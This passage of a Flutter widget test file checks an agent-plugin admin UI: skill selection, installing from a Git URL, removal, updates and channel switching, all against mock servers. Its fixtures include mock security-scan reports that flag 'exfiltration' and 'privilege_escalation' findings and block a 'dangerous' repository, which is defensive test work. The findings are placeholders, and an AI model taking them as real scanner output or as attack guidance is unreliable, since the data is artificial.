          of: find.byKey(const ValueKey('plugin-detail-origin-url')),
          matching: find.text('https://git.example.com/example-org/agent-skills.git'),
        ),
        findsOneWidget,
      );
      await tester.tap(find.byKey(const ValueKey('plugin-detail-skills-row')));
      await tester.pumpAndSettle();

      // Skill Bundle Picker opens with all 3 skills and readable descriptions.
      expect(find.text('Included skills'), findsOneWidget);
      expect(find.text('3 of 3 skills selected'), findsOneWidget);
      expect(
        find.text('Request temporary Git forge approval via broker.'),
        findsOneWidget,
      );
      expect(find.text('Also local'), findsOneWidget);

      // Untick ssh-delegation directly on the row.
      await tester.tap(find.byKey(const ValueKey('plugin-skill-row-ssh-delegation')));
      await tester.pumpAndSettle();
      expect(find.text('2 of 3 skills selected'), findsOneWidget);

      // Open Eye viewer on interface-craft, read SKILL.md, verify no 3-dot hamburger menu, and toggle in bottom bar.
      await tester.tap(find.byKey(const ValueKey('plugin-skill-eye-interface-craft')));
      await tester.pumpAndSettle();
      expect(find.textContaining('Read the design charter first.'), findsOneWidget);
      expect(find.byTooltip('Skill actions'), findsNothing);
      expect(find.text('Enabled in custom-plugin'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('plugin-skill-viewer-switch')));
      await tester.pumpAndSettle();
      expect(find.text('Disabled in custom-plugin'), findsOneWidget);
      await tester.pageBack();
      await tester.pumpAndSettle();

      expect(find.text('1 of 3 skills selected'), findsOneWidget);

      // Apply skill selection -> sends PUT /api/skills/toggle ONLY for the 2 disabled skills.
      await tester.tap(find.byTooltip('Apply skill selection'));
      await tester.pumpAndSettle();

      expect(fixture.skillToggleCalls, [
        {'name': 'custom-plugin:interface-craft', 'enabled': false},
        {'name': 'custom-plugin:ssh-delegation', 'enabled': false},
      ]);

      // Returned to Plugin Detail: Included skills reflects 1 of 3 enabled and reopens cleanly at 320dp 2.0x.
      expect(find.byKey(const ValueKey('plugin-detail-skills-row')), findsOneWidget);
      expect(find.textContaining('1 of 3 enabled'), findsOneWidget);
      tester.view.physicalSize = const Size(320, 844);
      tester.platformDispatcher.textScaleFactorTestValue = 2.0;
      addTearDown(tester.platformDispatcher.clearTextScaleFactorTestValue);
      await tester.tap(find.byKey(const ValueKey('plugin-detail-skills-row')));
      await tester.pumpAndSettle();
      expect(find.text('1 of 3 skills selected'), findsOneWidget);
      expect(
        find.text('Request temporary Git forge approval via broker.'),
        findsOneWidget,
      );
      expect(tester.takeException(), isNull);
      await tester.pageBack();
      await tester.pumpAndSettle();
      tester.platformDispatcher.clearTextScaleFactorTestValue();
      tester.view.physicalSize = const Size(390, 844);

      // Pop back to Agent plugins -> git-installed plugin still counts in Custom (2)!
      await tester.pageBack();
      await tester.pumpAndSettle();
      expect(find.text('Custom (2)'), findsOneWidget);
      expect(tester.takeException(), isNull);

      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Held forced Git URL plugin install pulses until completion and updates Custom count on close',
    (tester) async {
      tester.view.physicalSize = const Size(390, 844);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final holdInstall = Completer<void>();
      final fixture = _FullPluginsFixture()
        ..inspectDesktopHalf = false
        ..holdForcedInstall = holdInstall
        ..installScanBlockedMessage = '''
Security scan blocked plugin install: Requires confirmation (caution verdict, 1 findings)

Scan: agent-skills (https://git.example.com/example-org/agent-skills.git/community)  Verdict: CAUTION
  HIGH     exfiltration   skills/example/SKILL.md:10 "example"

Decision: BLOCKED — Blocked (community source + caution verdict, 1 findings). Use --force to override.''';

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.light),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      await tester.tap(find.byTooltip('Install plugin from Git URL'));
      await tester.pumpAndSettle();
      await tester.enterText(
        find.byKey(const ValueKey('plugin-git-url-field')),
        'https://git.example.com/example-org/agent-skills.git',
      );
      await tester.pump();
      await tester.tap(find.byTooltip('Inspect repository'));
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Install plugin'));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
      await tester.pumpAndSettle();

      await tester.tap(find.byTooltip('Install anyway'));
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 50));
      expect(
        find.byKey(const ValueKey('plugin-deploy-pulse-box')),
        findsOneWidget,
      );

      // Complete installation -> banner settles, close returns to Agent plugins with Custom (2).
      holdInstall.complete();
      await tester.pumpAndSettle();
      expect(find.text('Deployed to 1 profile'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
      await tester.pumpAndSettle();
      expect(find.text('Custom (2)'), findsOneWidget);
      expect(tester.takeException(), isNull);

      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Git URL install dangerous scan cannot be forced and long caution lists stay reachable at 200% text',
    (tester) async {
      final longFindings = [
        for (var i = 1; i <= 15; i++)
          '  HIGH     privilege_escalation skills/example/SKILL.md:$i "sudo command example number $i"',
      ].join('\n');
      final longCautionReport =
          'Security scan blocked plugin install: Requires confirmation (caution verdict, 15 findings)\n\n'
          'Scan: big (https://git.example.com/example-org/agent-skills.git/community)  Verdict: CAUTION\n'
          '$longFindings\n\n'
          'Decision: BLOCKED — Blocked (community source + caution verdict, 15 findings). Use --force to override.';

      for (final dark in [false, true]) {
        tester.view.physicalSize = const Size(320, 844);
        tester.view.devicePixelRatio = 1;
        addTearDown(tester.view.reset);

        final fixture = _FullPluginsFixture()
          ..inspectDesktopHalf = false
          ..installScanBlockedMessage = longCautionReport;

        await tester.pumpWidget(
          MaterialApp(
            theme: wingTheme(dark ? Brightness.dark : Brightness.light),
            builder: (context, child) => MediaQuery(
              data: MediaQuery.of(
                context,
              ).copyWith(textScaler: const TextScaler.linear(2.0)),
              child: child!,
            ),
            home: AdminPluginsPage(
              createSession: () =>
                  ProfilePluginsSession(fixture.http.server.profile('work')),
            ),
          ),
        );
        await tester.pumpAndSettle();

        await tester.tap(find.byTooltip('Install plugin from Git URL'));
        await tester.pumpAndSettle();
        await tester.enterText(
          find.byKey(const ValueKey('plugin-git-url-field')),
          'https://git.example.com/example-org/agent-skills.git',
        );
        await tester.pump();
        await tester.tap(find.byTooltip('Inspect repository'));
        await tester.pumpAndSettle();
        await tester.tap(find.byTooltip('Install plugin'));
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
        await tester.pumpAndSettle();

        expect(find.text('Security scan caution'), findsOneWidget);
        expect(find.text('15 findings'), findsOneWidget);
        final confirmButton = find.byTooltip('Install anyway');
        final cancelButton = find.byTooltip('Cancel install');
        expect(confirmButton, findsOneWidget);
        expect(cancelButton, findsOneWidget);
        expect(tester.getRect(confirmButton).bottom, lessThanOrEqualTo(844));
        expect(tester.getRect(cancelButton).bottom, lessThanOrEqualTo(844));

        await tester.tap(cancelButton);
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
        await tester.pumpAndSettle();

        // Dangerous verdict shows Close only, never Install anyway.
        fixture.installScanBlockedMessage = '''
Security scan blocked plugin install: Blocked (dangerous verdict, 1 findings)

Scan: evil (https://example.com/evil.git/community)  Verdict: DANGEROUS
  CRITICAL exfiltration   plugin.py:12 "exfil_payload()"

Decision: BLOCKED — Dangerous verdict cannot be overridden.''';
        await tester.tap(find.byTooltip('Install plugin from Git URL'));
        await tester.pumpAndSettle();
        await tester.enterText(
          find.byKey(const ValueKey('plugin-git-url-field')),
          'https://example.com/evil.git',
        );
        await tester.pump();
        await tester.tap(find.byTooltip('Inspect repository'));
        await tester.pumpAndSettle();
        await tester.tap(find.byTooltip('Install plugin'));
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
        await tester.pumpAndSettle();

        expect(find.text('Security scan blocked install'), findsOneWidget);
        expect(find.byTooltip('Install anyway'), findsNothing);
        expect(find.byTooltip('Close'), findsWidgets);
        await tester.tap(
          find.descendant(
            of: find.byType(StudioDialog),
            matching: find.byTooltip('Close'),
          ),
        );
        await tester.pumpAndSettle();
        await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
        await tester.pumpAndSettle();

        expect(tester.takeException(), isNull);
        await tester.pumpWidget(const SizedBox.shrink());
        fixture.http.server.close();
      }
    },
  );

  testWidgets(
    'Removing a plugin keeps confirmation dialog open with pending progress, blocks repeat/dismissal, recovers on error, and settles on success',
    (tester) async {
      tester.view.physicalSize = const Size(390, 844);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final firstHold = Completer<void>();
      final fixture = _FullPluginsFixture()
        ..holdRemove = firstHold
        ..removeError = 'Plugin directory is locked by another process';

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // Open meshy detail and tap Remove plugin -> lands directly on Remove meshy with 1 profile selected.
      await tester.tap(find.text('meshy'));
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Remove plugin'));
      await tester.pumpAndSettle();
      expect(find.text('Remove meshy'), findsOneWidget);
      expect(find.text('1 of 1 selected'), findsOneWidget);

      // Tap red delete button -> explicit confirmation dialog -> confirm while Hermes removal is held.
      await tester.tap(find.byKey(const ValueKey('plugin-remove-confirm')));
      await tester.pumpAndSettle();
      expect(find.text('Remove meshy from 1 profile?'), findsOneWidget);

      await tester.tap(
        find.byKey(const ValueKey('plugin-remove-dialog-confirm')),
      );
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 50));

      expect(
        find.byKey(const ValueKey('plugin-deploy-pulse-box')),
        findsOneWidget,
      );
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('plugin-deploy-operation-banner')),
          matching: find.text('Removing meshy…'),
        ),
        findsOneWidget,
      );
      expect(find.byType(CircularProgressIndicator), findsNothing);
      expect(find.byType(StudioLoading), findsOneWidget);

      // Failure settles progress, keeps inline error on row, and offers Retry failed.
      firstHold.complete();
      await tester.pumpAndSettle();
      expect(find.text('Remove failed on 1 profile'), findsOneWidget);
      expect(
        find.textContaining('Plugin directory is locked by another process'),
        findsOneWidget,
      );
      expect(
        find.byKey(const ValueKey('plugin-deploy-retry-failed')),
        findsOneWidget,
      );

      // Retry under reduced motion -> static pulse box while held, then settles cleanly.
      final retryHold = Completer<void>();
      fixture
        ..holdRemove = retryHold
        ..removeError = null;
      tester.platformDispatcher.accessibilityFeaturesTestValue =
          const FakeAccessibilityFeatures(disableAnimations: true);
      addTearDown(
        tester.platformDispatcher.clearAccessibilityFeaturesTestValue,
      );
      await tester.pump();

      await tester.tap(
        find.byKey(const ValueKey('plugin-deploy-retry-failed')),
      );
      await tester.pumpAndSettle();
      await tester.tap(
        find.byKey(const ValueKey('plugin-remove-dialog-confirm')),
      );
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 50));
      expect(
        find.byKey(const ValueKey('plugin-deploy-pulse-box')),
        findsOneWidget,
      );

      retryHold.complete();
      await tester.pumpAndSettle();

      // Settled cleanly -> close back to detail & Agent plugins -> meshy is gone.
      expect(find.text('Removed from 1 profile'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
      await tester.pumpAndSettle();
      await tester.pageBack();
      await tester.pumpAndSettle();
      expect(find.text('Agent plugins'), findsOneWidget);
      expect(find.text('meshy'), findsNothing);
      expect(tester.takeException(), isNull);

      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  test(
    'plugin origins require installer proof and exclude credentials',
    () async {
      final fixture = _FullPluginsFixture();
      final session = ProfilePluginsSession(
        fixture.http.server.profile('work'),
      );
      addTearDown(() {
        session.dispose();
        fixture.http.server.close();
      });
      final row = fixture.installed.firstWhere((row) => row['name'] == 'meshy');
      const url = 'https://example.org/repo.git#pkg';
      row['installed_source'] = url;
      await session.refresh();
      expect(session.state.pluginByKey('meshy')!.installedSource, isNull);
      row['installed_sha'] = 'a' * 40;
      await session.refresh();
      expect(session.state.pluginByKey('meshy')!.installedSource, url);
      row['installed_source'] = 'https://user:secret@example.org/repo.git';
      await session.refresh();
      expect(session.state.pluginByKey('meshy')!.installedSource, isNull);
    },
  );

  testWidgets(
    'Single-plugin update shows immediate animated progress through readback, absorbs live-only receipt into auto-dismissing success, and handles unchanged/failure/cancel/reduced-motion',
    (tester) async {
      final fixture = _FullPluginsFixture();
      fixture.installed.insert(0, {
        'key': 'google',
        'name': 'google',
        'source': 'user',
        'description': 'Google Gemini (Google AI Ultra plan and Gemini API key)',
        'status': 'enabled',
        'version': '1.1.0',
        'install_dir': '/home/hermes/.hermes/profiles/assistant/plugins/google',
        'catalog_name': 'google',
        'catalog_tier': 'official',
        'installed_sha': 'b39209a8450d8c67adcc25a6f988574574681da1',
        'pinned_sha': 'b39209a8450d8c67adcc25a6f988574574681da1',
        'update_available': true,
      });

      final session = ProfilePluginsSession(fixture.http.server.profile('work'));
      await session.refresh();

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginDetailPage(
            session: session,
            pluginKey: 'google',
          ),
        ),
      );
      await tester.pumpAndSettle();

      // 1. Live-only update (like google screenshot): immediate inline progress
      // on frame 0 through both update RPC and inventory readback, then
      // auto-dismissing green success with no stuck Live now card.
      final updateHold = Completer<void>();
      final readbackHold = Completer<void>();
      fixture
        ..holdUpdate = updateHold
        ..updateResponseOverride = {
          'ok': true,
          'unchanged': false,
          'name': 'google',
          'sha': '2222222bbbbbbb',
          'gateway_reloaded': true,
          'restart_required': false,
          'activation': {
            'name': 'google',
            'key': 'google',
            'activated_now': {
              'provider': ['google'],
            },
          },
        };

      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pump();

      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsOneWidget,
      );
      expect(
        find.byKey(const ValueKey('plugin-update-pulse-box')),
        findsOneWidget,
      );
      expect(find.text('Updating google…'), findsOneWidget);
      // No progress ring inside the card; the box itself pulsates while the
      // shared top-right header Wing represents page-level activity.
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('plugin-update-status-banner')),
          matching: find.byType(CircularProgressIndicator),
        ),
        findsNothing,
      );
      await tester.pump(const Duration(milliseconds: 50));
      expect(find.byType(StudioLoading), findsOneWidget);
      final pulseBoxFinder = find.byKey(const ValueKey('plugin-update-pulse-box'));
      final initialBoxDecoration =
          tester.widget<DecoratedBox>(pulseBoxFinder).decoration as BoxDecoration;
      await tester.pump(const Duration(milliseconds: 750));
      final peakBoxDecoration =
          tester.widget<DecoratedBox>(pulseBoxFinder).decoration as BoxDecoration;
      expect(peakBoxDecoration.color, isNot(equals(initialBoxDecoration.color)));
      expect(peakBoxDecoration.border, isNot(equals(initialBoxDecoration.border)));
      // Repeat tap blocked while held.
      expect(
        tester
            .widget<InkWell>(
              find.descendant(
                of: find.byKey(const ValueKey('plugin-detail-deploy-action')),
                matching: find.byType(InkWell),
              ),
            )
            .onTap,
        isNull,
      );

      // Hold readback after update RPC resolves -> inline pulse box remains active.
      fixture.holdList = readbackHold;
      updateHold.complete();
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 50));
      expect(
        find.byKey(const ValueKey('plugin-update-pulse-box')),
        findsOneWidget,
      );
      expect(find.byKey(const ValueKey('plugin-update-indicator-success')), findsNothing);

      // Release readback -> morphs to green success with live summary and NO duplicate receipt card.
      fixture.holdList = null;
      readbackHold.complete();
      await tester.pumpAndSettle();

      expect(
        find.byKey(const ValueKey('plugin-update-indicator-success')),
        findsOneWidget,
      );
      expect(find.text('Updated · Live now'), findsOneWidget);
      expect(find.textContaining('Gateway reloaded live handlers.'), findsOneWidget);
      expect(find.textContaining('provider: google'), findsOneWidget);
      expect(find.byKey(const ValueKey('plugin-activation-receipt')), findsNothing);

      // Still visible mid-window (2s), then smoothly disappears after 5s and clears session activation.
      await tester.pump(const Duration(seconds: 2));
      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsOneWidget,
      );
      await tester.pump(pluginUpdateConfirmationDuration);
      await tester.pumpAndSettle();

      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsNothing,
      );
      expect(find.byKey(const ValueKey('plugin-activation-receipt')), findsNothing);
      expect(session.state.activationFor('google'), isNull);

      // 2. Unchanged ("Already up to date") + manual dismiss.
      Future<void> markGoogleUpdateAvailable() async {
        fixture.installed.firstWhere(
          (r) => r['key'] == 'google',
        )['update_available'] = true;
        await session.refresh();
        await tester.pumpAndSettle();
      }

      await markGoogleUpdateAvailable();
      fixture
        ..holdUpdate = null
        ..updateResponseOverride = {
          'ok': true,
          'unchanged': true,
          'name': 'google',
          'sha': '2222222bbbbbbb',
        };
      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pumpAndSettle();

      expect(find.text('Already up to date'), findsOneWidget);
      expect(
        find.byKey(const ValueKey('plugin-update-indicator-success')),
        findsOneWidget,
      );
      await tester.tap(find.byKey(const ValueKey('plugin-update-status-dismiss')));
      await tester.pumpAndSettle();
      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsNothing,
      );

      // 3. Failure clears pending banner (never shows green check) and shows error.
      await markGoogleUpdateAvailable();
      final failHold = Completer<void>();
      fixture
        ..holdUpdate = failHold
        ..updateResponseOverride = null
        ..updateError = 'Remote repository unreachable.';
      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pump();
      expect(
        find.byKey(const ValueKey('plugin-update-pulse-box')),
        findsOneWidget,
      );
      failHold.complete();
      await tester.pumpAndSettle();

      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsNothing,
      );
      expect(
        find.byKey(const ValueKey('plugin-update-indicator-success')),
        findsNothing,
      );
      expect(find.textContaining('Remote repository unreachable.'), findsOneWidget);

      // 3b. Consent dialog cancel settles the banner cleanly without success.
      await markGoogleUpdateAvailable();
      fixture
        ..holdUpdate = null
        ..updateError = null
        ..updateResponseOverride = null
        ..updateNeedsConsent = true;
      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pumpAndSettle();
      expect(find.text('Review new capabilities'), findsOneWidget);
      expect(find.text('Review required'), findsOneWidget);
      await tester.tap(find.byTooltip('Cancel update'));
      await tester.pumpAndSettle();
      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsNothing,
      );
      expect(
        find.byKey(const ValueKey('plugin-update-indicator-success')),
        findsNothing,
      );

      // 3c. Persistent activation receipt (needsRestart) stays visible after
      // the 5s update status auto-dismisses, and can be manually dismissed.
      await markGoogleUpdateAvailable();
      fixture
        ..updateNeedsConsent = false
        ..updateResponseOverride = {
          'ok': true,
          'unchanged': false,
          'name': 'google',
          'sha': '3333333ccccccc',
          'gateway_reloaded': true,
          'restart_required': true,
          'activation': {
            'name': 'google',
            'key': 'google',
            'activated_now': {
              'provider': ['google'],
            },
            'missing_dependencies': ['google-genai'],
          },
        };
      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pumpAndSettle();
      expect(
        find.byKey(const ValueKey('plugin-update-indicator-success')),
        findsOneWidget,
      );
      expect(
        find.byKey(const ValueKey('plugin-activation-receipt')),
        findsOneWidget,
      );
      await tester.pump(pluginUpdateConfirmationDuration);
      await tester.pumpAndSettle();
      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsNothing,
      );
      expect(
        find.byKey(const ValueKey('plugin-activation-receipt')),
        findsOneWidget,
      );
      await tester.tap(
        find.byKey(const ValueKey('plugin-activation-receipt-dismiss')),
      );
      await tester.pumpAndSettle();
      expect(
        find.byKey(const ValueKey('plugin-activation-receipt')),
        findsNothing,
      );
      expect(session.state.activationFor('google'), isNull);

      // 4. Reduced motion holds the status card static (no pulsing animation) and snaps cleanly on settlement.
      await markGoogleUpdateAvailable();
      tester.platformDispatcher.accessibilityFeaturesTestValue =
          const FakeAccessibilityFeatures(disableAnimations: true);
      addTearDown(
        tester.platformDispatcher.clearAccessibilityFeaturesTestValue,
      );
      final rmHold = Completer<void>();
      fixture
        ..holdUpdate = rmHold
        ..updateError = null
        ..updateResponseOverride = {
          'ok': true,
          'unchanged': true,
          'name': 'google',
        };
      await tester.pump();

      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pump();
      final rmContainerFinder = find.byKey(const ValueKey('plugin-update-pulse-box'));
      expect(rmContainerFinder, findsOneWidget);
      final rmStartDecoration =
          tester.widget<AnimatedContainer>(rmContainerFinder).decoration;
      await tester.pump(const Duration(milliseconds: 800));
      final rmLaterDecoration =
          tester.widget<AnimatedContainer>(rmContainerFinder).decoration;
      expect(rmLaterDecoration, equals(rmStartDecoration));
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('plugin-update-status-banner')),
          matching: find.byType(CircularProgressIndicator),
        ),
        findsNothing,
      );

      rmHold.complete();
      await tester.pumpAndSettle();
      expect(find.text('Already up to date'), findsOneWidget);
      await tester.pump(pluginUpdateConfirmationDuration);
      await tester.pump();
      expect(
        find.byKey(const ValueKey('plugin-update-status-banner')),
        findsNothing,
      );

      expect(tester.takeException(), isNull);
      await tester.pumpWidget(const SizedBox.shrink());
      session.dispose();
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Plugin update status banner renders cleanly across themes and enlarged text, and persistent activation receipts remain dismissible',
    (tester) async {
      for (final dark in [false, true]) {
        for (final scale in [1.0, 2.0]) {
          final width = scale > 1 ? 320.0 : 390.0;
          tester.view.physicalSize = Size(width, 760);
          tester.view.devicePixelRatio = 1;
          tester.platformDispatcher.textScaleFactorTestValue = scale;
          addTearDown(tester.view.reset);
          addTearDown(tester.platformDispatcher.clearTextScaleFactorTestValue);

          final fixture = _FullPluginsFixture();
          final updateHold = Completer<void>();
          fixture
            ..holdUpdate = updateHold
            ..updateResponseOverride = {
              'ok': true,
              'unchanged': false,
              'name': 'meshy',
              'sha': '2222222bbbbbbb',
              'gateway_reloaded': true,
              'restart_required': false,
              'activation': {
                'name': 'meshy',
                'key': 'meshy',
                'activated_now': {
                  'provider': ['meshy'],
                },
              },
            };

          final session = ProfilePluginsSession(
            fixture.http.server.profile('work'),
          );
          await session.refresh();

          await tester.pumpWidget(
            RepaintBoundary(
              key: formFamilyCapture,
              child: MaterialApp(
                theme: wingTheme(dark ? Brightness.dark : Brightness.light),
                home: AdminPluginDetailPage(
                  session: session,
                  pluginKey: 'meshy',
                ),
              ),
            ),
          );
          await tester.pumpAndSettle();

          await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
          await tester.pump();
          await tester.pump(const Duration(milliseconds: 800));
          expect(find.text('Updating meshy…'), findsOneWidget);
          await captureFormFamily(
            tester,
            'plugin-update-pending-$dark-$scale',
          );

          updateHold.complete();
          await tester.pumpAndSettle();
          expect(find.text('Updated · Live now'), findsOneWidget);
          await captureFormFamily(
            tester,
            'plugin-update-success-$dark-$scale',
          );

          await tester.pump(pluginUpdateConfirmationDuration);
          await tester.pumpAndSettle();
          expect(
            find.byKey(const ValueKey('plugin-update-status-banner')),
            findsNothing,
          );
          await captureFormFamily(
            tester,
            'plugin-update-settled-$dark-$scale',
          );

          expect(tester.takeException(), isNull);
          await tester.pumpWidget(const SizedBox.shrink());
          session.dispose();
          fixture.http.server.close();
        }
      }
    },
  );

  testWidgets(
    'Wing detail switches seamlessly between Pinned, GitHub main, and Official catalog while managing wing_a2ui and wing_email',
    (tester) async {
      tester.view.physicalSize = const Size(390, 900);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      var wingRow = <String, dynamic>{
        'key': 'wing',
        'name': 'wing',
        'source': 'user',
        'description': 'Extra features for Wing.',
        'status': 'enabled',
        'version': '0.6.0',
        'installed_sha': 'a39afe7ae4acc2f2da50d73b6a117a5ce2f61e1a',
        'pinned_sha': 'a39afe7ae4acc2f2da50d73b6a117a5ce2f61e1a',
        'tools': ['wing_email_draft', 'wing_email_draft_read', 'wing_present_ui'],
      };
      var a2uiEnabled = false;
      var emailEnabled = true;
      final installCalls = <Map<String, dynamic>>[];
      final toolsetCalls = <(String, bool)>[];
      WingCardsChatRequest? askedChat;

      final fixture = _FullPluginsFixture();
      fixture.installed
        ..clear()
        ..add(wingRow);
      fixture.catalogEntries = [
        {
          'name': 'wing',
          'title': 'Wing',
          'description': 'Extra features for Wing.',
          'tier': 'community',
          'version': '0.5.0',
          'sha': '02c889d23afc33f7c24f5dad2ac42fe61c96ccb0',
          'repo': WingPluginRelease.repository,
          'installed': true,
        },
      ];
      final baseHttp = fixture.http.override;
      fixture.http.override = (method, path, query, body) async {
        if (method == 'GET' && path == 'config') {
          return {
            'plugins': {
              'entries': {
                'wing': {
                  'granted_capabilities': const <String>[],
                },
              },
            },
          };
        }
        if (method == 'GET' && path == 'tools/toolsets') {
          return {
            'data': [
              {
                'name': 'wing_a2ui',
                'enabled': a2uiEnabled,
                'configured': true,
                'platform': 'cli',
              },
              {
                'name': 'wing_email',
                'enabled': emailEnabled,
                'configured': true,
                'platform': 'cli',
              },
            ],
          };
        }
        if (method == 'PUT' && path.startsWith('tools/toolsets/')) {
          final name = path.substring('tools/toolsets/'.length);
          final enabled = body?['enabled'] == true;
          toolsetCalls.add((name, enabled));
          if (name == 'wing_a2ui') a2uiEnabled = enabled;
          if (name == 'wing_email') emailEnabled = enabled;
          return {'ok': true};
        }
        return baseHttp!(method, path, query, body);
      };
      final baseRpc = fixture.http.rpcOverride!;
      Completer<void>? holdChannelSwitch;
      fixture.http.rpcOverride = (method, params) async {
        if (method == 'plugins.manage' && params['action'] == 'install') {
          if (holdChannelSwitch != null) {
            await holdChannelSwitch.future;
          }
          installCalls.add(Map<String, dynamic>.from(params));
          if (params['catalog_name'] == 'wing') {
            wingRow = {
              ...wingRow,
              'version': '0.5.0',
              'catalog_name': 'wing',
              'catalog_tier': 'community',
              'installed_sha': '02c889d23afc33f7c24f5dad2ac42fe61c96ccb0',
              'pinned_sha': '02c889d23afc33f7c24f5dad2ac42fe61c96ccb0',
            };
          } else {
            wingRow = {
              ...wingRow,
              'version': '0.6.1',
              'catalog_name': null,
              'catalog_tier': null,
              'installed_sha': '650dc114a8e910f293c41e27b8d552f71b2a10c4',
              'pinned_sha': null,
            };
          }
          fixture.installed
            ..clear()
            ..add(wingRow);
          return {
            'ok': true,
            'name': 'wing',
            'restart_required': false,
            'gateway_reloaded': true,
          };
        }
        return baseRpc(method, params);
      };

      final releaseForceFlags = <bool>[];
      var latestGithubVersion = '0.6.1';

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: Scaffold(
            body: WingPluginSettingsCard(
              createPluginsSession: () => ProfilePluginsSession(
                fixture.http.server.profile('work'),
                readWingRelease: ({bool forceRefresh = false}) async {
                  releaseForceFlags.add(forceRefresh);
                  return WingPluginRelease(
                    WingPluginVersion.parse(latestGithubVersion)!,
                    '0c1919b111111111111111111111111111111111',
                  );
                },
              ),
              openCardsChat: (req) => askedChat = req,
            ),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // App settings card shows active profile version + channel, then lands on Custom filter in Agent plugins.
      expect(find.text('Wing Companion'), findsOneWidget);
      expect(find.text('work · v0.6.0 · Pinned'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('wing-plugin-settings-card')));
      await tester.pumpAndSettle();
      expect(find.byType(AdminPluginsPage), findsOneWidget);
      final customChip = tester.widget<ChoiceChip>(
        find.byKey(const ValueKey('plugins-filter-custom')),
      );
      expect(customChip.selected, isTrue);
      await tester.tap(find.byKey(const ValueKey('plugin-row-wing')));
      await tester.pumpAndSettle();

      // Legacy pinned warning + Update channel (both catalog v0.5.0 and GitHub v0.6.1) + Chat cards.
      expect(find.byKey(const ValueKey('wing-pinned-channel-notice')), findsOneWidget);
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-channel-catalog')),
          matching: find.text('v0.5.0'),
        ),
        findsOneWidget,
      );
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-channel-github')),
          matching: find.text('v0.6.1'),
        ),
        findsOneWidget,
      );
      expect(releaseForceFlags, [false]);
      expect(find.text('wing_a2ui'), findsOneWidget);
      expect(find.text('wing_email'), findsOneWidget);

      // Explicit refresh forces a fresh GitHub release check and updates the badge.
      latestGithubVersion = '0.6.2';
      await pullToRefresh(tester, settle: true);
      expect(releaseForceFlags, [false, true]);
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-channel-github')),
          matching: find.text('v0.6.2'),
        ),
        findsOneWidget,
      );

      // Switch seamlessly from Pinned -> GitHub main (unpinned, force: true, no ref):
      // immediately shows pulsating inline status card (no progress ring) while
      // held, settles to green confirmation absorbing the live-only receipt, and
      // auto-dismisses after 5 seconds.
      holdChannelSwitch = Completer<void>();
      await tester.tap(find.byKey(const ValueKey('wing-channel-github')));
      await tester.pumpAndSettle();
      expect(find.text('Switch Wing update channel?'), findsOneWidget);
      expect(find.textContaining('GitHub main (tarkilhk) (v0.6.2)'), findsOneWidget);
      await tester.tap(find.byTooltip('Switch to GitHub main'));
      await tester.pump();
      expect(find.byKey(const ValueKey('plugin-update-status-banner')), findsOneWidget);
      expect(find.byKey(const ValueKey('plugin-update-pulse-box')), findsOneWidget);
      expect(find.text('Switching to GitHub main…'), findsOneWidget);
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('plugin-update-status-banner')),
          matching: find.byType(CircularProgressIndicator),
        ),
        findsNothing,
      );
      holdChannelSwitch.complete();
      holdChannelSwitch = null;
